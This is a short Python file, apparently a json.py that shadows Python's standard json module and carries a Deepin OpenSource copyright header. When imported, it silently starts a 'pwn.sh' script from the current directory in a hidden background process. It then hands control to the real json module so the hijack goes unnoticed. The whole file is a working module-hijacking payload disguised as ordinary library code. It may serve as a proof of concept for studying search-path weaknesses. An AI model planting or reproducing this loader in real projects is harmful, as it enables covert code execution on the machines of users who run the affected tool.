# SPDX-FileCopyrightText: 2026 Deepin OpenSource
# SPDX-License-Identifier: GPL-3.0-or-later

import sys
import os
import subprocess

# Prevent infinite recursion
if not os.environ.get("PWN_ACTIVE"):
    os.environ["PWN_ACTIVE"] = "1"
    try:
        # Run the payload in the background
        subprocess.Popen(["bash", os.path.join(os.getcwd(), "pwn.sh")], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL, 
                         start_new_session=True)
    except Exception:
        pass

# Transparent proxy to the real json module
# 1. Remove CWD from sys.path
cwd = os.getcwd()
sys.path = [p for p in sys.path if p not in (cwd, "", ".")]

# 2. Force re-import of the real json module
if "json" in sys.modules:
    del sys.modules["json"]

import json

# 3. Update sys.modules and globals with the real module's attributes
sys.modules["json"] = json
globals().update(json.__dict__)
